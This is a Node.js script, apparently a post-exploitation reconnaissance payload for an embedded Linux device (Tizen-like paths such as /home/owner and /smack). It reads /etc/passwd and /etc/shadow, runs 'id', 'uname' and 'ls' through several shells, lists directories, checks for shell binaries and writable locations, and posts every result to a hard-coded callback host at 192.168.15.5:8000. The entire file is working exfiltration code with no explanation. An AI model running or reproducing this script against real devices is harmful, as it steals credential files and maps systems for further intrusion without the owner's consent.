var fs = require('fs');
var http = require('http');
var child = require('child_process');

var PC_HOST = '192.168.15.5';
var HTTP_PORT = 8000;

function sendData(action, data) {
    try {
        var postData = JSON.stringify(data);
        var req = http.request({
            hostname: PC_HOST, port: HTTP_PORT,
            path: '/callback?from=v4&action=' + encodeURIComponent(action),
            method: 'POST',
            headers: { 'Content-Type': 'application/json', 'Content-Length': Buffer.byteLength(postData) }
        });
        req.on('error', function(){});
        req.write(postData);
        req.end();
    } catch(e) {}
}

function tryRead(p) {
    try { return fs.readFileSync(p, 'utf8'); } catch(e) { return 'ERR:' + e.code; }
}
function tryReaddir(p) {
    try { return fs.readdirSync(p); } catch(e) { return 'ERR:' + e.code; }
}
function tryExecFile(bin, args) {
    try { return child.execFileSync(bin, args || [], { timeout: 3000 }).toString(); } catch(e) { return 'ERR:' + e.message.substring(0, 200); }
}

sendData('alive', { v: 4, time: new Date().toISOString() });

sendData('proc_self', {
    status: tryRead('/proc/self/status'),
    cmdline: tryRead('/proc/self/cmdline'),
    cgroup: tryRead('/proc/self/cgroup'),
    maps_head: tryRead('/proc/self/maps').substring(0, 2000)
});

sendData('system_files', {
    os_release: tryRead('/etc/os-release'),
    passwd: tryRead('/etc/passwd'),
    shadow: tryRead('/etc/shadow'),
    hostname: tryRead('/etc/hostname'),
    fstab: tryRead('/etc/fstab')
});

sendData('dirs', {
    root: tryReaddir('/'),
    bin: tryReaddir('/bin'),
    usr_bin_50: tryReaddir('/usr/bin').slice(0, 50),
    sbin: tryReaddir('/sbin'),
    tmp: tryReaddir('/tmp'),
    dev50: tryReaddir('/dev').slice(0, 50),
    home: tryReaddir('/home'),
    home_owner: tryReaddir('/home/owner')
});

sendData('shell_attempts', {
    sh: tryExecFile('/bin/sh', ['-c', 'id']),
    bash: tryExecFile('/bin/bash', ['-c', 'id']),
    busybox: tryExecFile('/usr/bin/busybox', ['id']),
    cat_passwd: tryExecFile('/bin/cat', ['/etc/passwd']),
    ls: tryExecFile('/bin/ls', ['-la', '/']),
    id: tryExecFile('/usr/bin/id'),
    uname: tryExecFile('/bin/uname', ['-a']),
});

sendData('smack', {
    self_current: tryRead('/proc/self/attr/current'),
    smack_dir: tryReaddir('/smack')
});

var shellBins = ['/bin/sh','/bin/bash','/bin/ash','/usr/bin/busybox','/bin/busybox',
    '/usr/bin/python','/usr/bin/python3','/usr/bin/node','/usr/bin/perl','/usr/bin/lua'];
var found = {};
shellBins.forEach(function(b) {
    try {
        var s = fs.statSync(b);
        found[b] = { mode: '0' + (s.mode & 0o7777).toString(8), uid: s.uid, size: s.size };
    } catch(e) { found[b] = null; }
});
sendData('shell_binaries', found);

var writeDirs = ['/','/tmp','/home/owner','/home/owner/share','/opt','/var/tmp','/dev/shm'];
var wr = {};
writeDirs.forEach(function(d) {
    try { fs.writeFileSync(d+'/.wtest','x'); fs.unlinkSync(d+'/.wtest'); wr[d]='WRITABLE'; }
    catch(e) { wr[d] = e.code; }
});
sendData('writable', wr);

sendData('devices', {
    proc_devices: tryRead('/proc/devices').substring(0, 1500)
});

sendData('done', { v: 4, time: new Date().toISOString() });
